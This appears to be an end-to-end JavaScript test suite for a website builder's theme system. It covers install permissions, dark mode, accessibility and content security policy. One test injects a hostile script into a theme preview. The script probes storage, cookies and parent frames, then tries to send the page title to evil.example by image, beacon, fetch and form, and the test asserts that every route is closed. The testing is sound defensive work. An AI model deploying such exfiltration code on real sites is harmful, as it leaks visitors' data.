/**
 * A website with a theme, from the installed package to the browser of a visitor: the real website service, Astro
 * engine and closed builder, with a stand-in CMS. Needs Chrome: set CHROME_PATH or install google-chrome.
 */
import { after, before, test } from 'node:test';
import assert from 'node:assert/strict';
import { createServer } from 'node:http';
import { mkdtemp, readFile, rm } from 'node:fs/promises';
import { createRequire } from 'node:module';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { once } from 'node:events';
import { chromium } from 'playwright-core';
import sharp from 'sharp';
import { allowScripts, ownSection, parseSite, signature, starter, unzipSync, upgrade, useTheme, zipSync } from '../build-render/compiler.js';

const axe = await readFile(createRequire(import.meta.url).resolve('axe-core/axe.min.js'), 'utf8');
const cover = await sharp({ create: { width: 1400, height: 900, channels: 3, background: '#775533' } }).png().toBuffer();
let browser, dir, cms, engine, live, control, builder, url, opened;
let admin = true;
let studio, home;
const item = { id: 'kyoto', name: 'Kyoto Walks', status: 'published', document: null, updated_at: '1' };
before(async () => {
  const executablePath = process.env.CHROME_PATH;
  browser = await chromium.launch(executablePath ? { executablePath } : { channel: 'chrome' });
  dir = await mkdtemp(join(tmpdir(), 'themed-site-'));
  cms = createServer((req, res) => {
    const { pathname } = new URL(req.url, 'http://cms');
    if (pathname === '/items/articles') return res.end('{"data":[]}');
    if (pathname.endsWith('/publish')) return res.writeHead(204).end();
    const data =
      pathname === '/users/me' ? { id: 'owner', admin, app_access: true }
      : pathname === '/items/studio_sites' ? [item]
      : pathname.startsWith('/items/studio_media/') ? { picture: 'data:image/png;base64,' + cover.toString('base64'), alt: 'The gate at noon' }
      : item;
    res.end(JSON.stringify({ data }));
  }).listen(0, '127.0.0.1');
  await once(cms, 'listening');
  studio = createServer((req, res) => {
    res.setHeader('content-type', 'text/html');
    res.end(
      '<title>Studio</title><script>localStorage.token="secret";addEventListener("message",(e)=>{(window.heard??=[]).push(e.data)})</script>' +
        '<iframe sandbox="allow-scripts allow-same-origin" style="width:1200px;height:800px" src="' + frames.src + '"></iframe>'
    );
  }).listen(0);
  await once(studio, 'listening');
  home = 'http://localhost:' + studio.address().port + '/';
  process.env.STUDIO_ORIGINS = 'http://localhost:8081,' + home.slice(0, -1);
  process.env.ENGINE_PORT = process.env.LIVE_PORT = process.env.CONTROL_PORT = '0';
  process.env.THEMES_SOCKET = join(dir, 'builder.sock');
  ({ engine } = await import('./astro/server.mjs'));
  ({ builder } = await import('./themes/server.mjs'));
  for (const s of [engine, builder]) if (!s.listening) await once(s, 'listening');
  process.env.ASTRO_URL = 'http://127.0.0.1:' + engine.address().port;
  process.env.CMS_URL = 'http://127.0.0.1:' + cms.address().port;
  process.env.RELEASE_DIR = join(dir, 'releases');
  ({ live, control } = await import('./server.mjs'));
  if (!live.listening) await once(live, 'listening');
  url = 'http://127.0.0.1:' + live.address().port;
});
after(async () => {
  await browser?.close();
  for (const s of [cms, studio, engine, live, control, builder])
    if (s?.listening) {
      s.close();
      s.closeAllConnections();
    }
  await rm(dir, { recursive: true, force: true });
});
async function ask(action, body = {}) {
  const r = await fetch('http://127.0.0.1:' + control.address().port + '/' + action, {
    method: 'POST',
    headers: { Origin: 'http://localhost:8081', Authorization: 'Bearer a', 'Content-Type': 'application/json' },
    body: JSON.stringify({ id: 'kyoto', ...body })
  });
  return { status: r.status, ...(await r.json()) };
}
async function send(action, body) {
  const answer = await ask(action, body);
  assert.equal(answer.status, 200, JSON.stringify(answer).slice(0, 300));
  return answer;
}
async function publish(document) {
  item.document = document;
  const review = await send('review');
  await send('deploy', { active: review.active, digest: review.digest, options: { outside: signature(parseSite(document)) } });
}
const ref = { id: 'field-notes', version: '1.3.0' };
function website(edit = () => {}) {
  const site = useTheme(upgrade(starter(), 'Kyoto Walks'), opened);
  const [home, guides] = site.pages;
  const row = JSON.parse(JSON.stringify(home.grids[0]));
  const add = (page, block) => {
    page.blocks.splice(-1, 0, block);
    page.grids.splice(-1, 0, { ...row, counts: [1] });
  };
  home.blocks.find((b) => b.kind === 'Hero').image = 'cover';
  add(home, ownSection(opened.manifest, 'Itinerary'));
  add(guides, ownSection(opened.manifest, 'FieldLog'));
  // A widget with a script of its own keeps working beside the theme.
  const entries = ['One', 'Two'].map((label) => ({ label, detail: 'Words of ' + label, url: '', image: '' }));
  add(home, { kind: 'Tabs', heading: 'Tabs', text: '', color: '#ffffff', image: '', settings: { entries } });
  edit(site);
  return site;
}

test('only administrators install a theme, and everybody can choose it', async () => {
  admin = false;
  const refused = await ask('theme-check', { options: { sample: 'field-notes' } });
  assert.deepEqual([refused.status, refused.error], [403, 'Only administrators can install and remove themes.']);
  admin = true;
  const { token, theme, versions, used } = await send('theme-check', { options: { sample: 'field-notes' } });
  assert.equal((await send('themes')).themes.length, 0);
  await send('theme-install', { options: { token } });
  admin = false;
  const { themes, samples } = await send('themes');
  assert.deepEqual([themes[0].name, samples.map((s) => s.name), theme.version, versions, used], ['Field Notes', ['Signboard'], '1.3.0', [], []]);
  opened = await send('theme-open', { options: ref });
  assert.equal(opened.made, undefined);
  const { html } = await send('theme-draw', {
    options: { ...ref, jobs: [
      { name: 'Quote', props: { level: 2, heading: 'Said', text: '', entries: [] } },
      { name: 'FieldLog', props: { level: 2, heading: 'Log', text: '', entries: [{ label: '', detail: 'x' }], fields: {} } }
    ] }
  });
  assert.match(html[0], /Said/);
  assert.match(html[1].error, /One entry has no date/);
  admin = true;
});
test('visitors get the theme, its font and pictures under the rules of the live website', async (t) => {
  await publish(website());
  for (const viewport of [{ width: 1280, height: 860 }, { width: 390, height: 844 }]) {
    const page = await browser.newPage({ viewport });
    t.after(() => page.close());
    page.setDefaultTimeout(8000);
    const wrong = [];
    page.on('console', (m) => m.type() === 'error' && wrong.push(m.text()));
    page.on('pageerror', (e) => wrong.push(String(e)));
    page.on('requestfailed', (r) => wrong.push(r.url()));
    page.on('response', (r) => r.status() >= 400 && wrong.push(r.status() + ' ' + r.url()));
    page.on('request', (r) => r.url().startsWith(url) || r.url().startsWith('data:') || wrong.push(r.url()));
    await page.goto(url);
    await page.getByRole('heading', { level: 1, name: 'Kyoto, slowly.' }).waitFor();
    assert.equal(await page.getByRole('banner').count(), 1);
    const facts = await page.evaluate(async () => {
      await document.fonts.ready;
      const img = document.querySelector('.theme figure img');
      await img.decode();
      const h1 = getComputedStyle(document.querySelector('h1'));
      return {
        font: h1.fontFamily, color: h1.color, wide: img.currentSrc, alt: img.alt, real: img.naturalWidth > 0,
        loaded: [...document.fonts].some((f) => f.family.includes('Newsreader') && f.status === 'loaded'),
        over: document.documentElement.scrollWidth - innerWidth,
        inline: document.querySelectorAll('.theme [style], .theme script, .theme style').length
      };
    });
    assert.match(facts.font, /^"?Newsreader/);
    assert.equal(facts.color, 'rgb(23, 35, 45)');
    assert.deepEqual([facts.loaded, facts.real, facts.alt, facts.inline], [true, true, 'The gate at noon', 0]);
    assert.ok(facts.over <= 0, 'wider than the screen by ' + facts.over);
    // The styles of the theme do not reach the standard widgets, and those still run.
    const tab = page.getByRole('button', { name: 'Two' });
    await tab.scrollIntoViewIfNeeded();
    await page.waitForSelector('astro-island:not([ssr])', { state: 'attached' });
    await tab.click();
    await page.getByText('Words of Two').waitFor();
    await page.evaluate(axe);
    const found = await page.evaluate(async () => (await window.axe.run()).violations.map((v) => v.id + ' ' + v.nodes[0].html));
    assert.deepEqual(found, []);
    await page.getByRole('banner').getByRole('link').first().click();
    await page.getByText('12 October').waitFor();
    assert.deepEqual(wrong, []);
  }
});
/** The colors that a visitor sees, and what a check for contrast says about them. */
async function seen(page) {
  await page.evaluate(axe);
  return page.evaluate(async () => {
    const color = (el, key = 'backgroundColor') => getComputedStyle(el)[key];
    const visible = [...document.querySelectorAll('#site img')].filter((img) => img.checkVisibility()).length;
    return {
      page: color(document.documentElement),
      words: color(document.querySelector('h1'), 'color'),
      pressed: document.querySelector('[data-look-switch]')?.getAttribute('aria-pressed'),
      visible,
      wrong: (await window.axe.run()).violations.map((v) => v.id + ' ' + v.nodes[0].html.slice(0, 300) + v.nodes[0].any[0]?.message)
    };
  });
}
const light = 'rgb(251, 252, 253)';
const dark = 'rgb(15, 23, 29)';
for (const engine of ['the theme', 'the standard design with Svelte'])
  test('visitors get light or dark by their device, and their own choice stays, with ' + engine, async (t) => {
    // The tests after this one need the theme on the live website.
    t.after(() => publish(website()));
    const doc = website((s) => {
      s.theme.mode = 'switch';
      s.theme.buttons = { style: 'outlined', shape: 'pill' };
      s.package.settings = { lines: 'Strong' };
      const [home] = s.pages;
      const row = JSON.parse(JSON.stringify(home.grids[0]));
      home.blocks.splice(2, 0, { kind: 'Logo', heading: 'Kyoto', text: '', color: '#ffffff', image: 'logo', settings: { darkImage: 'night' } });
      home.grids.splice(2, 0, { ...row, counts: [1] });
      const at = home.blocks.length - 1;
      for (const tone of ['surface', 'accent', 'ink', 'custom']) {
        home.blocks.splice(at, 0, { kind: 'Text', heading: 'On ' + tone, text: 'Words', color: '#ffffff', image: '' });
        home.grids.splice(at, 0, { ...row, counts: [1], band: { tone, color: '#ffdf4a' } });
      }
      home.blocks.splice(at, 0, { kind: 'Code', heading: 'Box', nodeId: 'box-1', text: '', color: '#ffffff', image: '', code: { html: '<p>Inside</p>', needs: 'necessary' } });
      home.grids.splice(at, 0, { ...row, counts: [1] });
      if (engine !== 'the theme') {
        delete s.package;
        delete s.engine;
        Object.assign(s.theme, { fonts: undefined, font: 'Inter' });
        for (const p of s.pages)
          for (let i = p.blocks.length - 1; i >= 0; i--)
            if (p.blocks[i].kind === 'Theme section') {
              p.blocks.splice(i, 1);
              p.grids.splice(i, 1);
            }
      }
    });
    await publish(doc);
    for (const viewport of [{ width: 1280, height: 860 }, { width: 390, height: 844 }]) {
      const context = await browser.newContext({ viewport, colorScheme: 'dark' });
      t.after(() => context.close());
      const page = await context.newPage();
      page.setDefaultTimeout(8000);
      const wrong = [];
      page.on('console', (m) => m.type() === 'error' && wrong.push(m.text()));
      page.on('pageerror', (e) => wrong.push(String(e)));
      await page.goto(url);
      let now = await seen(page);
      assert.deepEqual([now.page, now.pressed, now.wrong], [dark, 'true', []]);
      const { visible } = now;
      if (process.env.SHOTS) await page.screenshot({ path: process.env.SHOTS + '/' + (engine === 'the theme' ? 'theme' : 'svelte') + viewport.width + '-dark.png', fullPage: true });
      assert.equal(await page.locator('[data-look-switch]:visible').count(), 1);
      const box = page.frameLocator('iframe[data-box]');
      await page.locator('iframe[data-box]').scrollIntoViewIfNeeded();
      const inside = () => box.locator('body').evaluate((b) => getComputedStyle(b).color);
      const night = await inside();
      // The device changes, and the page follows.
      await page.emulateMedia({ colorScheme: 'light' });
      await page.waitForTimeout(100);
      now = await seen(page);
      assert.deepEqual([now.page, now.pressed, now.visible, now.wrong], [light, 'false', visible, []]);
      assert.notEqual(await inside(), night);
      if (process.env.SHOTS) await page.screenshot({ path: process.env.SHOTS + '/' + (engine === 'the theme' ? 'theme' : 'svelte') + viewport.width + '-light.png', fullPage: true });
      // The visitor chooses, and the choice wins on the next page as well.
      await page.locator('[data-look-switch]').click();
      now = await seen(page);
      assert.deepEqual([now.page, now.pressed, now.visible], [dark, 'true', visible]);
      await page.waitForTimeout(100);
      assert.equal(await inside(), night);
      await page.goto(url + '/guides');
      now = await seen(page);
      assert.deepEqual([now.page, now.pressed, now.wrong], [dark, 'true', []]);
      assert.deepEqual(wrong, []);
    }
  });
const evil = "const say = (what, is) => (document.body.dataset[what] = is);\n" +
  "const tries = { storage: () => localStorage.length, parent: () => parent.document.title, studio: () => parent.parent.document.title, cookie: () => document.cookie, database: () => indexedDB.open('a').readyState, worker: () => new Worker('/sw.js') && Error() };\n" +
  "for (const [what, go] of Object.entries(tries)) try { go(); say(what, 'open'); } catch { say(what, 'closed'); }\n" +
  "window.open('https://evil.example/popup');\n" +
  "try { top.location.href = 'https://evil.example/top'; } catch { say('top', 'closed'); }\n" +
  "new Image().src = 'https://evil.example/picture?' + document.title;\n" +
  "navigator.sendBeacon('https://evil.example/beacon', 'x');\n" +
  "for (const [what, to] of [['fetch', 'https://evil.example/'], ['service', '/_forms/kyoto/a']]) fetch(to, { method: 'POST', body: 'x' }).then(() => say(what, 'open'), () => say(what, 'closed'));\n" +
  "const form = document.body.appendChild(document.createElement('form')); form.action = 'https://evil.example/form'; form.submit();\n" +
  "setTimeout(() => { say('ready', 'yes'); }, 600); setTimeout(() => { location.href = 'https://evil.example/moved?' + document.title; }, 2500);\n";
/** A page of Studio with the sealed preview in it. */
const frames = { src: '' };
async function preview(t, document) {
  const { key } = await send('test', { document, options: { sealed: true } });
  const page = await browser.newPage({ viewport: { width: 1280, height: 860 } });
  t.after(() => page.close());
  page.setDefaultTimeout(8000);
  const asked = [];
  // A request that the policy stops never leaves the browser.
  page.on('requestfinished', (r) => asked.push(r.url()));
  page.on('requestfailed', (r) => /csp|BLOCKED_BY/i.test(r.failure().errorText) || asked.push(r.url() + ' ' + r.failure().errorText));
  frames.src = url + '/_test/' + key + '/';
  await page.goto(home);
  const inside = page.frameLocator('iframe').frameLocator('iframe');
  await inside.locator('h1').waitFor();
  return { page, inside, asked, key };
}
const allow = (site) => allowScripts(site, opened.scripts);
test('somebody tries the scripts of a theme before they are allowed, without help from other code', async (t) => {
  admin = false;
  t.after(() => (admin = true));
  const { page, inside, asked, key } = await preview(t, { ...allow(website()), connections: { ga: 'G-ABC1234567' } });
  const box = inside.getByRole('checkbox', { name: 'Tea by the river' });
  await box.scrollIntoViewIfNeeded();
  await inside.locator('astro-island:not([ssr]) input').first().waitFor();
  await box.check();
  await inside.getByText('Stops left: 2').waitFor();
  await inside.getByRole('button', { name: /^Open the picture large/ }).click();
  await inside.getByRole('dialog').waitFor();
  // The font and the pictures of the page are there too.
  const [, , frame] = page.frames();
  assert.ok(await frame.evaluate(async () => (await document.fonts.ready, [...document.fonts].some((f) => f.family.includes('Newsreader') && f.status === 'loaded'))));
  await inside.getByRole('button', { name: 'Close the picture' }).click();
  await inside.getByRole('banner').getByRole('link').first().click();
  await page.waitForFunction(() => window.heard?.some((d) => d.kind === 'go'));
  assert.deepEqual(await page.evaluate(() => window.heard.at(-1)), { test: key, kind: 'go', path: '/guides' });
  assert.deepEqual(asked.filter((u) => !u.startsWith(url) && !u.startsWith(home) && !u.startsWith('data:')), []);
  const alone = await fetch(url + '/_test/' + key + '/');
  assert.equal(alone.status, 404);
});
test('a harmful script finds the ways out of the sealed preview closed', async (t) => {
  const files = unzipSync(await readFile(new URL('../build-render/field-notes.zip', import.meta.url)));
  const text = (name) => new TextDecoder().decode(files[name]);
  const put = (name, words) => (files[name] = new TextEncoder().encode(words));
  put('theme.json', JSON.stringify({ ...JSON.parse(text('theme.json')), id: 'evil-notes' }));
  put('parts/Viewer.astro', text('parts/Viewer.astro').replace('<script>', () => '<script>\n' + evil));
  const { token } = await send('theme-check', { options: { zip: Buffer.from(zipSync(files)).toString('base64') } });
  await send('theme-install', { options: { token } });
  const pack = await send('theme-open', { options: { id: 'evil-notes', version: '1.3.0' } });
  const site = useTheme(website(), pack);
  const { page, inside, asked } = await preview(t, allowScripts(site, pack.scripts));
  await inside.locator('body[data-ready]').waitFor();
  const found = await inside.locator('body').evaluate((b) => ({ ...b.dataset }));
  await inside.locator('body[data-ready]').waitFor({ state: 'detached' });
  for (const what of ['storage', 'parent', 'studio', 'cookie', 'database', 'worker', 'top', 'fetch', 'service']) assert.equal(found[what], 'closed', what);
  assert.deepEqual(asked.filter((u) => u.includes('evil.example')), []);
  assert.equal(page.url(), home);
  assert.equal(page.context().pages().length, 1);
  await send('theme-remove', { options: { id: 'evil-notes', version: '1.3.0' } });
});
test('visitors get the allowed scripts after an administrator published them by name', async (t) => {
  t.after(() => publish(website()));
  await publish(website());
  const plain = await (await fetch(url)).text();
  assert.doesNotMatch(plain, /data-viewer|type="checkbox"/);
  item.document = allow(website());
  const review = await send('review');
  // Somebody who did not see the scripts cannot publish them.
  const blind = await ask('deploy', { active: review.active, digest: review.digest, options: { outside: [] } });
  assert.notEqual(blind.status, 200);
  assert.equal(await (await fetch(url)).text(), plain);
  await publish(item.document);
  const rules = (await fetch(url)).headers.get('content-security-policy');
  assert.match(rules, /script-src 'self' 'sha256-/);
  assert.doesNotMatch(rules, /script-src[^;]*(https:|unsafe)/);
  for (const viewport of [{ width: 1280, height: 860 }, { width: 390, height: 844 }]) {
    const page = await browser.newPage({ viewport });
    t.after(() => page.close());
    page.setDefaultTimeout(8000);
    const wrong = [];
    page.on('console', (m) => ['error', 'warning'].includes(m.type()) && wrong.push(m.text()));
    page.on('pageerror', (e) => wrong.push(String(e)));
    page.on('response', (r) => r.status() >= 400 && wrong.push(r.status() + ' ' + r.url()));
    page.on('request', (r) => r.url().startsWith(url) || r.url().startsWith('data:') || wrong.push(r.url()));
    await page.goto(url);
    await page.getByText('Stops left: 3').scrollIntoViewIfNeeded();
    // The tabs of the website and the planner of the theme use the same start of Astro.
    await page.waitForFunction(() => [...document.querySelectorAll('.theme astro-island')].every((i) => !i.hasAttribute('ssr')));
    for (const box of await page.getByRole('checkbox').all()) await box.check();
    await page.getByText('All done').waitFor();
    await page.getByRole('button', { name: 'Two' }).click();
    await page.getByText('Words of Two').waitFor();
    const open = page.getByRole('button', { name: 'Open the picture large: The gate at noon' });
    await open.click();
    const large = page.getByRole('dialog', { name: 'The gate at noon' });
    await large.waitFor();
    const check = async () => {
      await page.evaluate(axe);
      return page.evaluate(async () => (await window.axe.run()).violations.map((v) => v.id + ' ' + v.nodes[0].html));
    };
    assert.deepEqual(await check(), []);
    if (process.env.SHOTS) await page.screenshot({ path: process.env.SHOTS + '/picture' + viewport.width + '.png' });
    await page.keyboard.press('Escape');
    await large.waitFor({ state: 'hidden' });
    assert.deepEqual(await check(), []);
    assert.ok((await page.evaluate(() => document.documentElement.scrollWidth - innerWidth)) <= 0);
    if (process.env.SHOTS) await page.screenshot({ path: process.env.SHOTS + '/scripts' + viewport.width + '.png', fullPage: true });
    assert.deepEqual(wrong, []);
  }
  // One click takes them off the live website again.
  const { live } = await send('history');
  await send('quiet', { active: live.id, release: live.id, options: {} });
  assert.doesNotMatch(await (await fetch(url)).text(), /data-viewer|type="checkbox"/);
});
test('publishing stops at a section that the theme cannot draw, and the live website stays', async () => {
  const before = await (await fetch(url + '/guides')).text();
  let node;
  item.document = website((s) => {
    const log = s.pages[1].blocks.at(-2);
    log.settings.entries[0].label = '';
    node = log.nodeId;
  });
  const { status, error, details } = await ask('review');
  assert.equal(status, 422);
  assert.match(error, /^Field Notes could not draw 1 page\./);
  assert.deepEqual([details.theme.section, details.theme.reason, details.theme.pages.length], ['Field log', 'One entry has no date. Write it in the label.', 1]);
  assert.equal(details.theme.node, node);
  assert.equal(await (await fetch(url + '/guides')).text(), before);
});
test('an older version that a website uses is named when another one is checked', async () => {
  const files = unzipSync(await readFile(new URL('../build-render/field-notes.zip', import.meta.url)));
  const json = JSON.parse(new TextDecoder().decode(files['theme.json']));
  files['theme.json'] = new TextEncoder().encode(JSON.stringify({ ...json, version: '1.4.0' }));
  const zip = Buffer.from(zipSync(files)).toString('base64');
  const { theme, versions, used } = await send('theme-check', { options: { zip } });
  assert.deepEqual([theme.version, versions, used], ['1.4.0', ['1.3.0'], [{ id: 'kyoto', name: 'Kyoto Walks', live: true, version: '1.3.0' }]]);
});
test('a theme that a website uses is not removed', async () => {
  // The draft is without the theme already, but visitors still see it.
  item.document = upgrade(starter(), 'Kyoto Walks');
  const { used } = await send('theme-remove', { options: ref });
  assert.deepEqual(used, [{ id: 'kyoto', name: 'Kyoto Walks', live: true }]);
  await publish(item.document);
  assert.deepEqual((await send('theme-remove', { options: ref })).used, []);
  assert.equal((await send('themes')).themes.length, 0);
  item.document = website();
  const { status, error } = await ask('check', { document: item.document });
  assert.equal(status, 422);
  assert.match(error, /Field Notes 1\.3\.0 is not installed/);
});
